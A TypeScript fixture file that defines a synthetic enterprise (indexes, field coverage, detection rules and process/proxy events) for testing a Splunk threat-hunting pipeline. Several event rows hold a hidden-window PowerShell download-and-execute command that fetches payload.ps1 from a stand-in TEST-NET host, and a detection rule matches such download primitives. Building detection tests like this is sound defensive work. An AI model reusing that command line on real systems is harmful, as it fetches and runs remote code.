/**
 * The synthetic environment — brief §7, §25, §29.
 *
 * ONE definition, consumed by BOTH fake providers, and the reason is the whole
 * point of the two-plane design: knowledge and live evidence must describe the
 * SAME enterprise, or the disagreement-recording logic (§10) has nothing real to
 * disagree about and can never be tested.
 *
 * §29 constrains every value here: synthetic only, no company indexes, no real
 * detection rules, no internal hostnames, no real IPs or tokens. `acme:*`
 * sourcetypes, `host-001`, `user-a`, and `192.0.2.x` (TEST-NET-1, RFC 5737 —
 * reserved for documentation and never routable). SPLUNK-DOCS is fictitious.
 *
 * WHERE THE TWO PLANES DELIBERATELY DISAGREE
 *
 * Two disagreements are built in, because §10 requires the pipeline to handle
 * them and a fake that only ever agrees cannot exercise that:
 *
 *   1. `process_command_line` — knowledge lists it with confidence 0.7 and a
 *      vintage sourcedate; live observation confirms it at 96% coverage. That
 *      is agreement, and it is the ordinary case.
 *
 *   2. `parent_process_name` — knowledge lists it against
 *      `Endpoint.Processes` with confidence 0.9; live observation shows it at
 *      12% coverage on `acme:process`, i.e. present but unreliable. This is the
 *      `mismatch` case §10 describes, and it is the realistic one: the field
 *      EXISTS, so a naive existence check passes, and a query that groups by it
 *      silently drops 88% of the data.
 *
 *   3. `signature_status` — knowledge says it exists; live says it does not.
 *      The `absent` case.
 */

export const SYNTHETIC_SOURCE_ID = "SPLUNK-DOCS" as const
export const SYNTHETIC_LIVE_ID = "fake-splunk" as const
export const SYNTHETIC_NOW = "2026-09-01T00:00:00.000Z" as const

/**
 * TW-01: the time DOMAIN the synthetic estate occupies, which is also its
 * PRESENT — the instant "now" means here.
 *
 * This is not decoration. The live BOTSv1 estate ends in August 2016, and the
 * defect TW-01 removes is a window anchored to wall-clock now being sent there.
 * The fake has exactly the same shape of problem one level down: its events sit
 * on 2026-08-28 while the wall clock runs on, so a window resolved against the
 * real clock drifts out of the synthetic estate a few days after this file was
 * written — and every offline test would then be asserting against a search that
 * returned nothing for the honest reason that it was pointed at an empty period.
 *
 * Declaring the domain gives the fake its own clock, so the offline path
 * resolves, anchors and checks a window by the same rules as the live one
 * instead of by a clock nobody modelled.
 *
 * IT IS EXACTLY 30 DAYS ENDING AT `SYNTHETIC_NOW`, because that is what
 * `discoverIndexes` already reports (`overSeconds: 30 days`) and what the
 * synthetic event counts are stated over. Widening or narrowing it here would
 * silently restate the estate's retention.
 */
export const SYNTHETIC_ESTATE_WINDOW = {
  earliest: "2026-08-02T00:00:00.000Z",
  latest: SYNTHETIC_NOW,
} as const

/** Indexes the synthetic enterprise has, per the knowledge plane. */
export const SYNTHETIC_INDEXES = [
  {
    name: "endpoint",
    description: "Endpoint process, file and registry telemetry.",
    eventCount: 1_450_000,
  },
  {
    name: "network",
    description: "Proxy, DNS and firewall telemetry.",
    eventCount: 820_000,
  },
  {
    name: "auth",
    description: "Authentication and account-change telemetry.",
    eventCount: 310_000,
  },
] as const

/** Sourcetypes, per the knowledge plane, with the index they land in. */
export const SYNTHETIC_SOURCETYPES = [
  {
    name: "acme:process",
    index: "endpoint",
    description: "Process creation events, one event per process start.",
    coversConcepts: ["process creation", "credential access"],
    eventCount: 1_200_000,
  },
  {
    name: "acme:file",
    index: "endpoint",
    description: "File creation and modification events.",
    coversConcepts: ["file creation"],
    eventCount: 250_000,
  },
  {
    name: "acme:proxy",
    index: "network",
    description: "HTTP proxy request records.",
    coversConcepts: ["network connection", "payload download"],
    eventCount: 700_000,
  },
  {
    name: "acme:dns",
    index: "network",
    description: "DNS query records.",
    coversConcepts: ["network connection"],
    eventCount: 120_000,
  },
  {
    name: "acme:auth",
    index: "auth",
    description: "Interactive and network logon events.",
    coversConcepts: ["authentication", "account modification"],
    eventCount: 310_000,
  },
] as const

/**
 * Fields per sourcetype. `coverage` is the LIVE observation; `knowledgeType` is
 * what the knowledge plane claims, and `knowledgeConfidence` is how sure it is.
 *
 * `onlyKnowledge: true` marks a field the knowledge plane documents but that
 * live observation does not find — the §10 `absent` case.
 */
export interface SyntheticField {
  sourcetype: string
  name: string
  liveType: string
  liveCoverage: number
  sampleValues: readonly string[]
  knowledgeType?: string
  knowledgeConfidence?: number
  onlyKnowledge?: boolean
  /**
   * TH6C §8: the name that supersedes this one, when documentation says so.
   *
   * The DECLARED half of schema drift. `CommandLine` is documented, the
   * migration note records it renamed to `process_command_line`, and live
   * observation finds only the new name. Without this field the reconciler
   * could see the two facts but not that they were related, and §16 forbids
   * inferring the relation from the shape of the live data.
   */
  renamedTo?: string
}

export const SYNTHETIC_FIELDS: readonly SyntheticField[] = [
  // ── acme:process ─────────────────────────────────────────────────────────
  {
    sourcetype: "acme:process",
    name: "process_name",
    liveType: "string",
    liveCoverage: 0.99,
    sampleValues: ["powershell.exe", "cmd.exe", "svchost.exe", "chrome.exe"],
    knowledgeType: "string",
    knowledgeConfidence: 0.95,
  },
  {
    sourcetype: "acme:process",
    name: "process_command_line",
    liveType: "string",
    liveCoverage: 0.96,
    sampleValues: [
      "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -Command Get-Process",
      "C:\\Windows\\System32\\cmd.exe /c whoami",
      "C:\\Program Files\\Acme\\Agent\\agent.exe --run",
    ],
    knowledgeType: "string",
    knowledgeConfidence: 0.7,
  },
  {
    sourcetype: "acme:process",
    name: "parent_process_name",
    liveType: "string",
    // Present, but on a minority of events. The knowledge plane claims it
    // broadly; this is the disagreement case §10 requires.
    liveCoverage: 0.12,
    sampleValues: ["services.exe", "explorer.exe"],
    knowledgeType: "string",
    knowledgeConfidence: 0.9,
  },
  { sourcetype: "acme:process", name: "process_id", liveType: "number", liveCoverage: 1, sampleValues: ["4412", "8812"], knowledgeType: "number", knowledgeConfidence: 0.95 },
  { sourcetype: "acme:process", name: "user_name", liveType: "string", liveCoverage: 0.93, sampleValues: ["user-a", "user-b", "SYSTEM"], knowledgeType: "string", knowledgeConfidence: 0.95 },
  { sourcetype: "acme:process", name: "host_name", liveType: "string", liveCoverage: 0.98, sampleValues: ["host-001", "host-014"], knowledgeType: "string", knowledgeConfidence: 0.95 },
  {
    sourcetype: "acme:process",
    name: "signature_status",
    liveType: "string",
    // §10 `absent`: documented, not observed.
    liveCoverage: 0,
    sampleValues: [],
    knowledgeType: "string",
    knowledgeConfidence: 0.8,
    onlyKnowledge: true,
  },

  // ── the superseded names (§8 schema drift) ───────────────────────────────
  //
  // These entries model the DOCUMENTATION's half of a migration, not live data:
  // the knowledge plane still carries them (older runbooks, the detection
  // catalogue), while live observation finds neither. `liveCoverage: 0` is what
  // "the previous names are no longer populated" looks like from Splunk's side.
  //
  // `renamedTo` is the declared link. Without it the reconciler would have two
  // unrelated absent fields and no reason to connect them to their successors,
  // and the honest verdict would be `unresolved` — which is what a real
  // enterprise with no migration note would get. TH6C §8 asks for the case
  // where the note EXISTS.
  {
    sourcetype: "acme:process",
    name: "CommandLine",
    liveType: "string",
    liveCoverage: 0,
    sampleValues: [],
    knowledgeType: "string",
    // Lower than the successor's 0.7: the document that carries this name is a
    // migration note describing the past, not a current schema dictionary.
    knowledgeConfidence: 0.6,
    renamedTo: "process_command_line",
  },
  {
    sourcetype: "acme:process",
    name: "ParentProcessName",
    liveType: "string",
    liveCoverage: 0,
    sampleValues: [],
    knowledgeType: "string",
    knowledgeConfidence: 0.6,
    renamedTo: "parent_process_name",
  },

  // ── acme:file ────────────────────────────────────────────────────────────
  { sourcetype: "acme:file", name: "file_name", liveType: "string", liveCoverage: 0.99, sampleValues: ["update.ps1", "report.docx"], knowledgeType: "string", knowledgeConfidence: 0.9 },
  { sourcetype: "acme:file", name: "file_path", liveType: "string", liveCoverage: 0.97, sampleValues: ["C:\\Users\\user-a\\Downloads\\update.ps1"], knowledgeType: "string", knowledgeConfidence: 0.9 },
  { sourcetype: "acme:file", name: "file_hash_sha256", liveType: "string", liveCoverage: 0.65, sampleValues: ["a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90"], knowledgeType: "string", knowledgeConfidence: 0.5 },
  { sourcetype: "acme:file", name: "host_name", liveType: "string", liveCoverage: 0.98, sampleValues: ["host-001"], knowledgeType: "string", knowledgeConfidence: 0.95 },
  { sourcetype: "acme:file", name: "user_name", liveType: "string", liveCoverage: 0.9, sampleValues: ["user-a"], knowledgeType: "string", knowledgeConfidence: 0.95 },

  // ── acme:proxy ───────────────────────────────────────────────────────────
  { sourcetype: "acme:proxy", name: "url", liveType: "string", liveCoverage: 0.94, sampleValues: ["http://192.0.2.10/payload.ps1", "https://docs.example.invalid/index.html"], knowledgeType: "string", knowledgeConfidence: 0.9 },
  { sourcetype: "acme:proxy", name: "dest_host", liveType: "string", liveCoverage: 0.99, sampleValues: ["192.0.2.10", "docs.example.invalid"], knowledgeType: "string", knowledgeConfidence: 0.9 },
  { sourcetype: "acme:proxy", name: "http_user_agent", liveType: "string", liveCoverage: 0.88, sampleValues: ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)"], knowledgeType: "string", knowledgeConfidence: 0.7 },
  { sourcetype: "acme:proxy", name: "src_ip", liveType: "string", liveCoverage: 0.95, sampleValues: ["192.0.2.41"], knowledgeType: "string", knowledgeConfidence: 0.9 },
  { sourcetype: "acme:proxy", name: "host_name", liveType: "string", liveCoverage: 0.92, sampleValues: ["host-001"], knowledgeType: "string", knowledgeConfidence: 0.9 },
  { sourcetype: "acme:proxy", name: "bytes_out", liveType: "number", liveCoverage: 0.85, sampleValues: ["14821"], knowledgeType: "number", knowledgeConfidence: 0.7 },

  // ── acme:dns ─────────────────────────────────────────────────────────────
  { sourcetype: "acme:dns", name: "query", liveType: "string", liveCoverage: 0.97, sampleValues: ["docs.example.invalid"], knowledgeType: "string", knowledgeConfidence: 0.9 },
  { sourcetype: "acme:dns", name: "answer", liveType: "string", liveCoverage: 0.7, sampleValues: ["192.0.2.10"], knowledgeType: "string", knowledgeConfidence: 0.6 },
  { sourcetype: "acme:dns", name: "host_name", liveType: "string", liveCoverage: 0.9, sampleValues: ["host-001"], knowledgeType: "string", knowledgeConfidence: 0.9 },

  // ── acme:auth ────────────────────────────────────────────────────────────
  { sourcetype: "acme:auth", name: "user_name", liveType: "string", liveCoverage: 0.99, sampleValues: ["user-a", "user-b"], knowledgeType: "string", knowledgeConfidence: 0.95 },
  { sourcetype: "acme:auth", name: "action", liveType: "string", liveCoverage: 0.99, sampleValues: ["logon", "logoff", "logon-failed"], knowledgeType: "string", knowledgeConfidence: 0.9 },
  { sourcetype: "acme:auth", name: "src_ip", liveType: "string", liveCoverage: 0.91, sampleValues: ["192.0.2.55"], knowledgeType: "string", knowledgeConfidence: 0.9 },
  { sourcetype: "acme:auth", name: "host_name", liveType: "string", liveCoverage: 0.88, sampleValues: ["host-014"], knowledgeType: "string", knowledgeConfidence: 0.9 },
]

/**
 * Accelerated data models. Their PRESENCE is what decides whether the optimizer
 * may consider `tstats` (§14, §26 E/F) — so the fake exposes exactly one, and
 * the tests assert that a sourcetype with no model never produces `tstats`.
 */
export const SYNTHETIC_DATA_MODELS = [
  {
    name: "Endpoint.Processes",
    model: "Endpoint",
    accelerated: true,
    fields: ["process_name", "process_command_line", "user_name", "host_name", "process_id"],
  },
  {
    name: "Endpoint.Files",
    model: "Endpoint",
    accelerated: false,
    fields: ["file_name", "file_path", "host_name"],
  },
] as const

/** §7: the enterprise's house rules — ADVISORY, and the optimizer's inputs. */
export const SYNTHETIC_GUIDELINES = [
  {
    id: "g-scope-index",
    kind: "scope-index-explicitly",
    statement:
      "Always name the index explicitly. A search without an index term scans every index the account can read.",
  },
  {
    id: "g-avoid-transaction",
    kind: "avoid-transaction",
    statement:
      "Do not use transaction. It buffers events and has caused search-head saturation; use stats with a bounded span instead.",
  },
  {
    id: "g-prefer-datamodel",
    kind: "prefer-data-model",
    statement:
      "For process telemetry, prefer the accelerated Endpoint.Processes data model via tstats. It is roughly an order of magnitude cheaper than raw event search.",
    dataModel: "Endpoint.Processes",
  },
  {
    id: "g-bound-time",
    kind: "bound-time-range",
    statement:
      "Always bound earliest and latest. An unbounded search is never appropriate against production data.",
  },
  {
    id: "g-limit-fields",
    kind: "limit-fields",
    statement:
      "Select only the fields the search needs. Wide event projection dominates cost on raw searches.",
  },
] as const

/** §7, §24: existing detections. At least one overlaps the §25 hunt. */
export const SYNTHETIC_EXISTING_DETECTIONS = [
  {
    id: "det-ps-download",
    name: "Suspicious PowerShell Download",
    description:
      "Detects PowerShell invoking a web download primitive against an external host.",
    // Syntactically plausible synthetic SPL. Not a real rule, per §29.
    spl: "index=endpoint sourcetype=acme:process process_name=powershell.exe process_command_line=\"*-DownloadString*\" OR process_command_line=\"*Invoke-WebRequest*\" | stats count by host_name user_name",
    indexes: ["endpoint"],
    coversTelemetryConcepts: ["process creation", "network connection", "payload download"],
    falsePositiveNotes:
      "Fires on administrative scripts that use Invoke-WebRequest for package retrieval.",
  },
  {
    id: "det-brute-force-auth",
    name: "Repeated Failed Logons",
    description: "Detects many failed logons for one account in a short window.",
    spl: "index=auth sourcetype=acme:auth action=logon-failed | stats count by user_name src_ip | where count > 10",
    indexes: ["auth"],
    coversTelemetryConcepts: ["authentication"],
    falsePositiveNotes: "Fires on service accounts with stale cached credentials.",
  },
] as const

/**
 * The behavioral ground truth of the synthetic enterprise (§25).
 *
 * §25 asks for "fake data with normal PowerShell, administrative scripts, one
 * suspicious download pattern, multiple hosts/users". The shape below is what
 * the fake Splunk provider aggregates over, so a hunt that narrows correctly
 * finds the ONE suspicious pattern and a hunt that does not finds only noise.
 *
 * Every value is synthetic: `host-00N`, `user-a`/`user-b`/`user-c`, and
 * `192.0.2.x` — TEST-NET-1, reserved by RFC 5737 for exactly this purpose.
 */
export interface SyntheticProcessRow {
  host: string
  user: string
  processName: string
  commandLine: string
  /** How many times this combination occurred. Drives the counts. */
  count: number
  /** Set on the one genuinely suspicious pattern. */
  suspicious: boolean
}

export const SYNTHETIC_PROCESS_ROWS: readonly SyntheticProcessRow[] = [
  // Normal interactive PowerShell — the bulk of the volume.
  { host: "host-001", user: "user-a", processName: "powershell.exe", commandLine: "powershell.exe -NoProfile -Command Get-Process", count: 412, suspicious: false },
  { host: "host-014", user: "user-b", processName: "powershell.exe", commandLine: "powershell.exe -NoProfile -Command Get-Service", count: 388, suspicious: false },
  { host: "host-022", user: "user-c", processName: "powershell.exe", commandLine: "powershell.exe -Command Get-EventLog -LogName System", count: 205, suspicious: false },

  // Administrative scripts — the named false-positive source.
  { host: "host-001", user: "user-a", processName: "powershell.exe", commandLine: "powershell.exe -File C:\\ProgramData\\Acme\\Scheduled\\Inventory.ps1", count: 96, suspicious: false },
  { host: "host-014", user: "user-b", processName: "powershell.exe", commandLine: "powershell.exe -File C:\\ProgramData\\Acme\\Scheduled\\PatchReport.ps1", count: 88, suspicious: false },
  { host: "host-022", user: "user-c", processName: "powershell.exe", commandLine: "powershell.exe -File C:\\ProgramData\\Acme\\Scheduled\\Inventory.ps1", count: 74, suspicious: false },

  // Software deployment tooling — another FP source, deliberately present.
  { host: "host-001", user: "SYSTEM", processName: "powershell.exe", commandLine: "powershell.exe -File C:\\ProgramData\\Acme\\Deploy\\Install-Agent.ps1", count: 51, suspicious: false },

  // THE ONE genuinely suspicious pattern (§25).
  { host: "host-014", user: "user-b", processName: "powershell.exe", commandLine: "powershell.exe -NoProfile -WindowStyle Hidden -Command IEX (New-Object Net.WebClient).DownloadString('http://' + '192.0.2.10/payload.ps1')", count: 7, suspicious: true },
  // The same actor on a second host — so the hunt sees a pattern, not a one-off.
  { host: "host-022", user: "user-c", processName: "powershell.exe", commandLine: "powershell.exe -NoProfile -WindowStyle Hidden -Command IEX (New-Object Net.WebClient).DownloadString('http://' + '192.0.2.10/payload.ps1')", count: 3, suspicious: true },
]

/** Proxy rows, so a network-side mapping has real synthetic data behind it. */
export interface SyntheticProxyRow {
  host: string
  destHost: string
  url: string
  count: number
  suspicious: boolean
}

export const SYNTHETIC_PROXY_ROWS: readonly SyntheticProxyRow[] = [
  { host: "host-001", destHost: "docs.example.invalid", url: "https://docs.example.invalid/index.html", count: 640, suspicious: false },
  { host: "host-014", destHost: "docs.example.invalid", url: "https://docs.example.invalid/guide.html", count: 512, suspicious: false },
  { host: "host-014", destHost: "192.0.2.10", url: "http://192.0.2.10/payload.ps1", count: 7, suspicious: true },
  { host: "host-022", destHost: "192.0.2.10", url: "http://192.0.2.10/payload.ps1", count: 3, suspicious: true },
]

/**
 * Raw events for the EVIDENCE stage (§25), keyed by the dimensions a narrowing
 * query would use. Bounded by construction: the fake provider clamps to
 * `budget.maxRawEvents` regardless.
 */
export interface SyntheticEvent {
  host: string
  user: string
  processName: string
  commandLine: string
  destHost?: string
  occurredAt: string
  suspicious: boolean
}

export const SYNTHETIC_EVENTS: readonly SyntheticEvent[] = [
  { host: "host-001", user: "user-a", processName: "powershell.exe", commandLine: "powershell.exe -NoProfile -Command Get-Process", occurredAt: "2026-08-28T09:14:02.000Z", suspicious: false },
  { host: "host-014", user: "user-b", processName: "powershell.exe", commandLine: "powershell.exe -File C:\\ProgramData\\Acme\\Scheduled\\PatchReport.ps1", occurredAt: "2026-08-28T09:15:41.000Z", suspicious: false },
  { host: "host-022", user: "user-c", processName: "powershell.exe", commandLine: "powershell.exe -Command Get-EventLog -LogName System", occurredAt: "2026-08-28T09:16:20.000Z", suspicious: false },
  { host: "host-014", user: "user-b", processName: "powershell.exe", commandLine: "powershell.exe -NoProfile -WindowStyle Hidden -Command IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/payload.ps1')", destHost: "192.0.2.10", occurredAt: "2026-08-28T09:41:07.000Z", suspicious: true },
  { host: "host-022", user: "user-c", processName: "powershell.exe", commandLine: "powershell.exe -NoProfile -WindowStyle Hidden -Command IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/payload.ps1')", destHost: "192.0.2.10", occurredAt: "2026-08-28T10:02:55.000Z", suspicious: true },
]

/** The behaviour concepts the synthetic detections cover (§24 overlap). */
export const SYNTHETIC_CONCEPT_VOCABULARY = [
  "process creation",
  "network connection",
  "payload download",
  "file creation",
  "authentication",
  "credential access",
  "account modification",
] as const
